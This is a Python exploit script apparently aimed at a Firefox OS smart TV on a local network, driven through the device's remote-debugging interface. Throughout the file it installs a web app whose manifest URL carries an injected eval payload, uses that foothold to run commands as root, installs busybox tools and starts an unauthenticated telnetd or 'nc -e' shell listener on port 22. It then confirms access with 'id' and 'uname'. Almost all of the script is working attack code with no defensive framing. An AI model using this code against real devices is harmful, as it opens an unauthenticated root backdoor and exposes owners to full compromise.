import sys, json, time, io, zipfile, socket
sys.path.insert(0, '/tmp')
from bridge_client import req

TV = "192.168.178.165"
LOGIN = ("#!/tmp/sh\n"
         "PATH=/tmp/bin:/usr/local/bin:/usr/local/sbin:/usr/bin:/usr/sbin:/sbin:/bin\n"
         "export PATH\n"
         "exec /tmp/sh -i\n")

# ---- root bridge ----
STAGE = open('/tmp/stage2_bridge.js').read()
ts = int(time.time()) % 100000
host = "z%d" % (ts % 10000)
P = "eval(content.wrappedJSObject.__cmd);"
AID = "');" + P + ";('@" + host
MU = "app://" + AID + "/manifest.webapp"
man = {"name": "P", "version": "1.0", "launch_path": "/index.html",
       "type": "privileged", "permissions": {"systemXHR": {}}}
meta = {"origin": "app://" + host, "manifestURL": MU, "installOrigin": "app://" + host}
req({"op": "webapps", "type": "install",
     "params": {"appId": "pg%05d" % ts, "manifest": man, "metadata": meta},
     "want": ["appId", "error"], "timeout": 15})

def find():
    r = req({"op": "webapps", "type": "getAppActor", "params": {"manifestURL": MU},
             "want": ["actor", "error"], "timeout": 10})
    return next((p["actor"] for p in r.get("packets", [])
                  if isinstance(p.get("actor"), dict)), None)

actor = None
for _ in range(4):
    req({"op": "webapps", "type": "launch", "params": {"manifestURL": MU},
         "want": ["error"], "timeout": 10})
    for _ in range(5):
        time.sleep(1)
        actor = find()
        if actor: break
    if actor: break
if not actor:
    sys.exit("no frame")
tab = actor["actor"]; con = actor["consoleActor"]
req({"op": "raw", "to": tab, "type": "attach", "want": ["type"], "timeout": 8})

def ev(e):
    r = req({"op": "raw", "to": con, "type": "evaluateJS", "params": {"text": e},
             "want": ["result", "exception", "error"], "timeout": 30})
    for p in r.get("packets", []):
        if "result" in p: return p["result"]
        if p.get("exception"): return "EXC " + str(p["exception"])
        if p.get("error"): return "ERR " + str(p["error"])
    return None

ev("window.__cmd=%s;String(window.__cmd.length)" % json.dumps(STAGE))
buf = io.BytesIO()
with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("manifest.webapp", json.dumps({"name": "X", "version": "1.0",
                                               "launch_path": "/index.html", "type": "web"}))
data = buf.getvalue()
r = req({"op": "webapps", "type": "uploadPackage", "params": {"bulk": False},
         "want": ["actor"], "timeout": 10})
u = next((p["actor"] for p in r.get("packets", []) if isinstance(p.get("actor"), str)), None)
for off in range(0, len(data), 4096):
    req({"op": "raw", "to": u, "type": "chunk",
         "params": {"chunk": data[off:off + 4096].decode("latin-1")},
         "want": ["written"], "timeout": 10})
req({"op": "raw", "to": u, "type": "done", "params": {}, "want": ["__x__"], "timeout": 2})
req({"op": "webapps", "type": "install", "params": {"appId": AID, "upload": u},
     "want": ["appId", "error"], "timeout": 20})
time.sleep(2)

def sh(cmd):
    rc = ev("window.__rq=%s;(window.__rc=(window.__rc||0)+1)" % json.dumps(cmd))
    for _ in range(120):
        time.sleep(0.15)
        if str(ev("String(window.__rr)")) == str(rc):
            return ev("String(window.__rs)")
    return "TIMEOUT"

print("bridge 1+1 ->", sh("1+1"))
print("mkdir bin:", str(sh("spawn('/tmp/busybox',['mkdir','-p','/tmp/bin'])"))[:40])
print("mkdir devpts:", str(sh("spawn('/tmp/busybox',['mkdir','-p','/dev/pts'])"))[:40])
time.sleep(0.3)
print("install applets:", str(sh("spawn('/tmp/busybox',['--install','-s','/tmp/bin'])"))[:40])
time.sleep(0.5)
print("applets ls:", str(sh("ls('/tmp/bin')"))[:180])

# login wrapper (sets PATH, starts interactive sh); chmod 0755
print("write login:", str(sh("wr('/tmp/login',%s)" % json.dumps(LOGIN)))[:20])
print("chmod login:", str(sh("(function(){var x=C.classes['@mozilla.org/file/local;1'].createInstance(Ci.nsILocalFile);x.initWithPath('/tmp/login');x.permissions=parseInt('755',8);return x.permissions})( )"))[:20])
print("mount devpts:", str(sh("spawn('/tmp/busybox',['mount','-t','devpts','devpts','/dev/pts'])"))[:40])
time.sleep(0.3)
print("ls /dev/pts:", str(sh("ls('/dev/pts')"))[:80])

def portopen():
    try:
        s = socket.create_connection((TV, 22), timeout=3); s.close(); return True
    except Exception:
        return False

print("telnetd:", str(sh("spawn('/tmp/busybox',['telnetd','-p','22','-l','/tmp/login'])"))[:40])
time.sleep(1.5)
if not portopen():
    print("telnetd no; nc -lk:")
    print(" ", str(sh("spawn('/tmp/busybox',['nc','-lk','-p','22','-e','/tmp/login'])"))[:40])
    time.sleep(1.5)
print("port 22 open:", portopen())

# verify with telnetlib (handles telnet negotiation) if telnetd, else raw
def verify():
    try:
        import telnetlib
        tn = telnetlib.Telnet(TV, 22, timeout=5)
        time.sleep(0.5)
        tn.write(b"id; echo MARK; uname -a; ls /\n")
        out = tn.read_until(b"MARK", timeout=5)
        time.sleep(0.3)
        try: out += tn.read_very_eager()
        except Exception: pass
        tn.close()
        return out.decode("utf-8", "replace")
    except Exception as e:
        try:
            s = socket.create_connection((TV, 22), timeout=4); s.settimeout(2)
            time.sleep(0.3); s.sendall(b"id; echo MARK; uname -a; ls /\n")
            out = b""; t = time.time()
            while time.time() - t < 4:
                try:
                    d = s.recv(4096)
                    if not d: break
                    out += d
                except socket.timeout:
                    break
            s.close(); return out.decode("utf-8", "replace")
        except Exception as e2:
            return "ERR " + repr(e2)

# Put the multiline result below the heading for easier scanning.
print("PROBE:\n" + verify())
